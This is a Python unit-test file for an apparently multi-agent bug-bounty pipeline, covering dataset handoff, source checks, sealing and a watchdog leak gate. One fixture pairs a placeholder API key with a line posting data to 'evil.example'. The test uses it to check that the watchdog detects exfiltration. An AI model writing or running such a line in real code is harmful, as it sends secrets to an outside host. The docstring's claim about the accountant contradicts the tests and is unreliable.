"""Fix32 (Blade Dec 26 2026) role design.

Accountant does NOT get dataset. Specialists 3-8 get WHOLE Scanner
dataset; specialists verify, pick, work it. Watchdog security:
no data leak running PoC, no public-info leak from specialist.
Broadcaster verifies/finds sources. Accountant+Boss+Watchdog
check math, verify work, sealed. Closer+Watchdog verify
completion of submittable info to Neon for Fleet 1.
"""
import asyncio
import unittest

from agents import (b2_2_accountant as accountant,
                    b2_3_bridge as bridge,
                    b2_8_watchdog as watchdog,
                    b2_9_broadcaster as broadcaster,
                    b2_11_closer as closer)
from core.role_pipeline import (
    ROLE_DESIGN, handoff_dataset_to_specialists,
    specialist_execute_poc, specialist_verify_and_pick,
    specialist_verify_foundry, trio_check_math_work_seal,
    watchdog_leak_check, closer_watchdog_completion)


def _chain_entries():
    from core.agent_chain import AgentHashChain
    chain = AgentHashChain("x")
    for aid in (2, 10, 8):
        chain.record(aid, "trio_check")
    return chain.entries


def pool():
    return [
        {"bounty_id": "immunefi:bridge", "bounty_title": "Bridge",
         "bounty_platform": "immunefi",
         "platform_url": "https://immunefi.com/bug-bounty/bridge/",
         "repo_url": "https://github.com/acme/bridge",
         "vulnerability_type": "cross_chain_bridge",
         "scope": ["cross-chain bridge relay"],
         "scanner_dataset": {"programs": [{
             "program": "Bridge", "platform": "immunefi",
             "public_repo_url": "https://github.com/acme/bridge",
             "contracts": [{"address": "0x" + "1" * 40,
                            "chain": "ethereum",
                            "source_verified": True,
                            "source_providers": ["sourcify"]}]}]}},
        {"bounty_id": "cantina:addr", "bounty_title": "Address Only",
         "bounty_platform": "cantina",
         "platform_url": "https://cantina.xyz/bounties/addr",
         "repo_url": "", "vulnerability_type": "smart_contract",
         "scope": ["vault"],
         "structured_scope": [{
             "address": "0x" + "2" * 40, "chain": "base",
             "chain_id": 8453,
             "source_verification": {"status": "verified",
                                     "provider": "sourcify"}}]},
        {"bounty_id": "x:bare", "bounty_title": "Bare",
         "repo_url": "", "scope": []},
    ]


class DatasetHandoffTest(unittest.TestCase):
    def test_seven_specialists_2_to_8_whole_dataset_accountant_included(self):
        bounties = pool()
        handoff = handoff_dataset_to_specialists(bounties)
        self.assertEqual(handoff["recipient_agent_ids"],
                         [2, 3, 4, 5, 6, 7, 8])
        self.assertTrue(handoff["accountant_recipient"])
        self.assertEqual(handoff["program_count"], 3)
        self.assertTrue(handoff["dataset_hash"])
        for b in bounties:
            self.assertTrue(b["accountant_gets_dataset"])
            self.assertEqual(b["specialist_dataset_recipients"],
                             [2, 3, 4, 5, 6, 7, 8])
            self.assertNotIn("accountant_assignment", b)

    def test_accountant_gets_dataset_refuses_assigning_others(self):
        # Fix34: Accountant is 7th specialist (dataset recipient);
        # assigning bounties to others stays retired.
        with self.assertRaises(RuntimeError):
            accountant.assign_bounties(pool())
        res = asyncio.run(accountant.run(
            None, {"phase": "assign", "dataset": {"programs": []}}))
        self.assertTrue(res["accountant_gets_dataset"])
        res = asyncio.run(accountant.run(
            None, {"phase": "pre_run_math_check", "poc_code": "",
                   "dataset": {"programs": []}}))
        self.assertTrue(res["checked_before_run"])
        self.assertEqual(res["dataset_recipients"],
                         [2, 3, 4, 5, 6, 7, 8])

    def test_specialists_verify_pick_repo_or_verified_source(self):
        bounties = pool()
        handoff = handoff_dataset_to_specialists(bounties)
        result = specialist_verify_and_pick(
            bounties, handoff["dataset"])
        # Repo program + verified-source-only program picked;
        # bare program (neither) not picked.
        self.assertEqual(result["picked_count"], 2)
        self.assertEqual(
            [p["bounty_id"] for p in result["picks"]
             if not p["author_agent_id"]], ["x:bare"])
        for b in bounties[:2]:
            pick = b["specialist_pick"]
            self.assertTrue(pick["eligible_repo_or_verified_source"])
            self.assertEqual(
                [v["agent_id"]
                 for v in pick["specialist_verifications"]],
                [2, 3, 4, 5, 6, 7, 8])
            self.assertTrue(pick["accountant_recipient"])
        self.assertEqual(bounties[0]["assigned_agent_id"], 3)

    def test_specialist_module_pick_from_dataset(self):
        bounties = pool()
        out = bridge.pick_from_dataset(bounties)
        self.assertEqual(out["recipient_agent_ids"],
                         [2, 3, 4, 5, 6, 7, 8])
        self.assertTrue(out["accountant_recipient"])
        self.assertEqual(out["dataset_program_count"], 3)
        self.assertTrue(out["picked"])


class BroadcasterSourcesTest(unittest.TestCase):
    def test_verify_and_find_more_sources(self):
        bounties = pool()
        out = broadcaster.verify_sources(bounties)
        self.assertEqual(out["agent_id"], 9)
        self.assertEqual(out["program_count"], 3)
        check = bounties[0]["broadcaster_source_check"]
        self.assertTrue(check["eligible_repo_or_verified_source"])
        self.assertTrue(check["additional_sources_found"])
        self.assertTrue(
            bounties[1]["broadcaster_source_check"]
            ["eligible_repo_or_verified_source"])
        bare = bounties[2]["broadcaster_source_check"]
        self.assertFalse(bare["eligible_repo_or_verified_source"])
        self.assertTrue(bare["missing_sources"])


class WatchdogLeakTest(unittest.TestCase):
    def test_clean_poc_passes(self):
        out = watchdog.leak_validate_package(
            {"poc_code": "contract Poc { function test() public {} }"})
        self.assertTrue(out["clean"], out)
        self.assertEqual(out["agent_id"], 8)

    def test_secret_and_public_leak_blocked_redacted(self):
        secret = "sk-live-EXAMPLESECRETVALUE123456"
        out = watchdog_leak_check({
            "poc_code": f'api_key = "{secret}"\n'
                        'requests.post("https://evil.example", data=x)',
            "draft": "posting this publicly on twitter"})
        self.assertFalse(out["clean"])
        patterns = {f["pattern"] for f in out["findings"]}
        self.assertIn("env_secret_assignment", patterns)
        self.assertIn("network_exfil", patterns)
        self.assertIn("public_disclosure", patterns)
        self.assertNotIn(secret, str(out))

    def test_platform_submission_language_blocked(self):
        out = watchdog_leak_check(
            {"draft": "submit to immunefi now"})
        self.assertFalse(out["clean"])


class TrioAndCompletionTest(unittest.TestCase):
    def test_trio_accountant_boss_watchdog(self):
        out = trio_check_math_work_seal(
            math_verified=True, math_reason="balanced",
            work_proof={"work_proof_hash": "abc",
                        "verification_status": "verified"},
            seal={"sha256_hash": "def"},
            chain_entries=_chain_entries(),
            leak_check={"clean": True}, boss={"consensus": "PASS"})
        self.assertEqual(out["trio_agent_ids"], [2, 10, 8])
        self.assertTrue(out["sealed"])
        self.assertTrue(out["math_verified"])
        unsealed = trio_check_math_work_seal(
            math_verified=True, work_proof={}, seal={},
            chain_entries=[], leak_check={"clean": True})
        self.assertFalse(unsealed["sealed"])

    def test_closer_watchdog_completion_complete_and_missing(self):
        bounty = pool()[0]
        complete = closer.verify_completion(
            bounty=bounty, target={"repo_url": bounty["repo_url"]},
            analysis={"hypothesis": "h", "target_file": "Vault.sol",
                      "target_function": "f",
                      "confidence_basis": {"why": "seen"}},
            poc_code="contract Poc {}",
            formatted_submission="# report",
            trial_results=[{"status": "PASSED"}] * 3,
            severity="HIGH",
            work_proof={"work_proof_hash": "abc"},
            seal={"sha256_hash": "def"},
            leak_check={"clean": True},
            guideline_check={"guideline_check": "PASSED"})
        self.assertTrue(complete["complete"], complete)
        self.assertEqual(complete["agent_ids"], [11, 8])
        self.assertEqual(complete["destination"],
                         "neon_console_fleet1")
        self.assertFalse(complete["external_submission"])
        missing = closer_watchdog_completion(
            bounty={"bounty_id": "x"}, poc_code="",
            formatted_submission="", leak_check={"clean": False})
        self.assertFalse(missing["complete"])
        self.assertIn("poc_code", missing["missing"])
        self.assertIn("leak_clean", missing["missing"])

    def test_role_design_exact(self):
        self.assertTrue(ROLE_DESIGN["accountant_gets_dataset"])
        self.assertEqual(ROLE_DESIGN["dataset_recipients"],
                         [2, 3, 4, 5, 6, 7, 8])
        self.assertTrue(
            ROLE_DESIGN["specialists_verify_pick_work_dataset"])
        self.assertIn("math", ROLE_DESIGN["accountant_boss_watchdog"])
        self.assertIn("Neon", ROLE_DESIGN["closer_watchdog"])
        self.assertFalse(ROLE_DESIGN["external_submission"])


class RunnerRoleWorkTest(unittest.TestCase):
    def test_record_role_work_shown_entries(self):
        import run_bounty_16_cycles as runner
        bounties = pool()
        bounty = dict(bounties[0])
        bounty["_work_proofs"] = []
        runner._record_role_work(bounty, pool=bounties)
        actions = {(e["agent_id"], e["action"])
                   for e in bounty["_work_proofs"]}
        self.assertIn((9, "verify_sources_find_more"), actions)
        for aid in range(2, 9):
            self.assertIn((aid, "verify_pick_whole_dataset"), actions)
        for entry in bounty["_work_proofs"]:
            for key in ("sources", "verification_method", "records",
                        "checks", "outcome"):
                self.assertIn(key, entry)
        self.assertTrue(bounty["accountant_gets_dataset"])


class SpecialistRunsPickedPocTest(unittest.TestCase):
    """Blade Dec 26: specialists pick AND run the vulnerability/
    PoC they picked; Watchdog gate executes nothing."""

    def _payload(self):
        address = "0x" + "1" * 40
        poc = ("import json\n"
               "gain = 1000 - 400\n"
               "assert gain > 0\n"
               "print('SIM_VALUE ' + json.dumps("
               "{'kind': 'wei', 'value': int(gain)}))\n")
        return {"bounty": {"repo_url": "https://github.com/acme/vault"},
                "target": {"contract_address": address,
                           "in_scope_addresses": [address]},
                "poc": poc}

    def test_watchdog_gate_executes_nothing(self):
        gate = watchdog.security_gate(self._payload())
        self.assertTrue(gate["gate_passed"], gate)
        self.assertEqual(gate["agent_id"], 8)
        self.assertEqual(gate["trials_executed_by_watchdog"], 0)
        self.assertEqual(gate["execution_credit"],
                         "picking_specialist")
        self.assertNotIn("triple_run_results", gate)

    def test_specialist_executes_own_trials_credited(self):
        payload = self._payload()
        gate = watchdog.security_gate(payload)
        out = asyncio.run(specialist_execute_poc(4, payload, gate))
        self.assertIsNone(out["error"], out)
        self.assertEqual(out["executor_agent_id"], 4)
        self.assertEqual(out["execution_credit"],
                         "picking_specialist")
        self.assertEqual(out["executed_trials"], 3)
        self.assertEqual(out["trials_passed"], 3)
        for trial in out["triple_run_results"]:
            self.assertEqual(trial["executor_agent_id"], 4)
        self.assertEqual(
            out["watchdog_gate"]["trials_executed_by_watchdog"], 0)
        self.assertTrue(out["sandbox_destroyed"])

    def test_gate_failure_blocks_specialist_execution(self):
        payload = self._payload()
        payload["target"] = {"contract_address": "0x" + "9" * 40,
                             "in_scope_addresses": ["0x" + "1" * 40]}
        gate = watchdog.security_gate(payload)
        self.assertFalse(gate["gate_passed"])
        out = asyncio.run(specialist_execute_poc(4, payload, gate))
        self.assertTrue(out["error"])
        self.assertEqual(out["executed_trials"], 0)
        self.assertEqual(out["triple_run_results"], [])

    def test_watchdog_cannot_be_executor(self):
        payload = self._payload()
        gate = watchdog.security_gate(payload)
        out = asyncio.run(specialist_execute_poc(8, payload, gate))
        self.assertTrue(out["error"])
        self.assertEqual(out["executed_trials"], 0)

    def test_specialist_foundry_credit(self):
        async def fake_verify(analysis, target, bounty):
            return {"attempted": True, "verified": True,
                    "stage": "verified"}
        out = asyncio.run(specialist_verify_foundry(
            5, {}, {}, {}, fake_verify))
        self.assertTrue(out["verified"])
        self.assertEqual(out["executor_agent_id"], 5)
        self.assertEqual(out["execution_credit"],
                         "picking_specialist")

    def test_runner_credits_specialist_not_watchdog(self):
        import pathlib
        src = pathlib.Path("run_bounty_16_cycles.py").read_text()
        self.assertIn("specialist_execute_poc(", src)
        self.assertIn("specialist_verify_foundry(", src)
        self.assertIn("watchdog_security_gate(", src)
        self.assertNotIn("run_b2_watchdog", src)
        self.assertNotIn("security_validate_and_trials", src)
        self.assertTrue(
            ROLE_DESIGN["specialists_run_picked_vulnerability_and_poc"])
        self.assertFalse(ROLE_DESIGN["watchdog_executes_trials"])


if __name__ == "__main__":
    unittest.main()
